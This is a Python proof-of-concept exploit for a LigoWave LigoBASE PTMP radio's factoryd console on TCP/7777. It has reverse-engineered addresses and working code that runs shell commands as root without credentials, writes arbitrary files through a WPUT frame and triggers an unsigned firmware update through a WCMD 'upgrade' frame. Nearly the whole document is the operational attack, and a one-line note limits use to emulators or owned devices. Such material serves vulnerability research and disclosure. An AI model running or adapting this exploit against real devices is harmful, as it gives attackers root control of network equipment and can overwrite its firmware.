#!/usr/bin/env python3
"""PoC: unauthenticated root command execution and firmware-update trigger through the
factoryd TCP/7777 console.

LigoWave LigoBASE PTMP (MA-1), firmware PTMP.MA-1.v7.55-1.47069 (B07-08, 2017-08-30).
utilbox sha256 860fdd173945dbb206dd5170774f38c2678388394a922c6b08f4bad90f33b98a

`factoryd` is a symlink to the utilbox multi-call binary.  In daemon mode (`factoryd -d`, started
by /usr/lib/calibration/start:81 when the device boots in calibration mode) it binds TCP/7777
(IPv4+IPv6) and forks a child for every connection (accept 0xf570, fork 0xf5b0).  No credential is
ever requested.  The child treats the first received chunk as follows:

  * no binary magic (RTEE/WXEE/WXDA/WXEA/WCMD/WPUT/WGET/WXFA)  -> executed verbatim:
        0xfb7c  mov  r0, r4            ; received text, CR/LF stripped
        0xfb80  ldr  r1, [pc]          ; "r"
        0xfb84  bl   popen             ; /bin/sh -c <text> as uid 0, output streamed to the client
        0xff14..0xffbc  fread()/send() loop, then the 4-byte terminator "$END"
  * "WPUT" | u32 | name[64] | u32 size | data   -> arbitrary file write as root (0xfd14-0xfe34)
  * "WCMD" | u32 len | "upgrade"               -> built-in firmware upgrade (0xfbf8-0xfc58):
        the child writes "upgrade\n" into the control pipe; the listener (0x109f8-0x10a34) then
        closes its sockets and runs the console interpreter 0xeec8, whose "upgrade" branch is
            0xf2c8  ldr  r1, [pc]        ; "upgrade"
            0xf2dc  ldr  r0, [pc]        ; "/usr/sbin/fwupdate"
            0xf2e4  bl   popen           ; vendor updater, no signature check, then reboot

The script opens plain TCP connections only and
  1. runs `id`, reads the firmware version and identifies the parent process,
  2. creates and reads back a marker file,
  3. stages an invalid image at /tmp/fwupdate.bin with the WPUT frame and runs the vendor
     updater through the shell fallback,
  4. stages a second file and sends the framed built-in "WCMD upgrade".

Only to be run against an emulator / a device you own.

Usage:
    python3 factoryd_7777_poc.py --host 127.0.0.1 --port 7777 [--transcript out.txt]
"""
import argparse
import hashlib
import socket
import struct
import sys

END = b"$END"
MARKER_TEXT = "written via unauthenticated factoryd TCP/7777 (B07-08 PoC)"
# shows the process that spawned the shell: popen() -> /bin/sh -c <text>, parent = factoryd child
PARENT_CMD = ('echo "shell=$$ parent=$PPID exe=$(readlink /proc/$PPID/exe) '
              'stat=$(cut -d" " -f1-4 /proc/$PPID/stat)"')


class Session:
    def __init__(self, host, port, out, title):
        self.out = out
        self.s = socket.create_connection((host, port), timeout=10)
        self.log(f"$ nc {host} {port}        # {title}; no credentials are ever sent")

    def log(self, line):
        # keep transcript lines short enough for a screenshot
        line = line.rstrip("\r\n")
        if len(line) > 100:
            line = line[:97] + "..."
        print(line)
        self.out.write(line + "\n")

    def _recv_end(self, timeout=25):
        self.s.settimeout(timeout)
        buf = b""
        try:
            while END not in buf:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                buf += chunk
        except socket.timeout:
            pass
        return buf

    def _reply(self, data):
        ok = data.endswith(END)
        for line in data[:-4].replace(b"\r", b"").decode("utf-8", "replace").split("\n"):
            if line.strip():
                self.log(f"<<< {line}")
        self.log("<<< $END" if ok else "<<< (connection closed / timeout: no $END)")

    def cmd(self, c, timeout=25):
        self.log(f">>> {c}")
        self.s.sendall(c.encode() + b"\n")
        data = self._recv_end(timeout)
        self._reply(data)

    def wput(self, name, data, tag, timeout=25):
        frame = b"WPUT" + struct.pack("<I", 0) + name.encode().ljust(64, b"\0") + struct.pack("<I", len(data)) + data
        self.log(f">>> WPUT frame ({tag}): name={name} size={len(data)} md5={hashlib.md5(data).hexdigest()}")
        self.s.sendall(frame)
        self._reply(self._recv_end(timeout))

    def wcmd(self, text, timeout=25):
        self.log(f">>> WCMD frame: {text!r} (framed built-in command)")
        self.s.sendall(b"WCMD" + struct.pack("<I", len(text)) + text.encode())
        self._reply(self._recv_end(timeout))

    def closed_by_server(self):
        self.s.settimeout(5)
        try:
            more = self.s.recv(64)
            what = "data" if more else "EOF"
        except ConnectionResetError:
            what = "RST"
        except socket.timeout:
            what = "still open"
        except OSError as e:
            what = f"closed (errno {e.errno})"
        self.log(f"<<< recv() after $END: {what} (session handler exited)")


def payload(tag):
    return (f"B07-08 FACTORYD PoC stage {tag}: not a firmware image. ".encode() * 40)[:2048]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=7777)
    ap.add_argument("--transcript", default=None)
    a = ap.parse_args()
    out = open(a.transcript, "w") if a.transcript else sys.stdout
    try:
        s = Session(a.host, a.port, out, "connection 1")
        s.cmd("id")
        s.cmd("cat /usr/lib/version")
        s.cmd(PARENT_CMD)
        s.cmd(f'echo "{MARKER_TEXT}" > /tmp/B07-08_poc.txt')
        s.cmd("cat /tmp/B07-08_poc.txt")
        s.cmd("ls -la /tmp/ | grep -i fwupdate; echo rc=$?")
        # --- path A: shell fallback -> vendor updater on an attacker-staged file
        s.wput("/tmp/fwupdate.bin", payload("A"), "A")
        s.cmd("ls -l /tmp/fwupdate.bin; md5sum /tmp/fwupdate.bin")
        s.cmd("/usr/sbin/fwupdate 2>&1", timeout=90)
        s.cmd("ls -la /tmp/ | grep -i fwupdate")
        s.cmd("rm -f /tmp/.fwupdate.bin")
        # --- path B: staged file for the framed built-in "upgrade"
        s.wput("/tmp/fwupdate.bin", payload("B"), "B")
        s.cmd("ls -l /tmp/fwupdate.bin; md5sum /tmp/fwupdate.bin")
        s.cmd("echo done > /tmp/B07-08_done")
        s.s.close()

        s = Session(a.host, a.port, out, "connection 2")
        s.wcmd("upgrade")
        s.closed_by_server()
        s.s.close()
    finally:
        if a.transcript:
            out.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
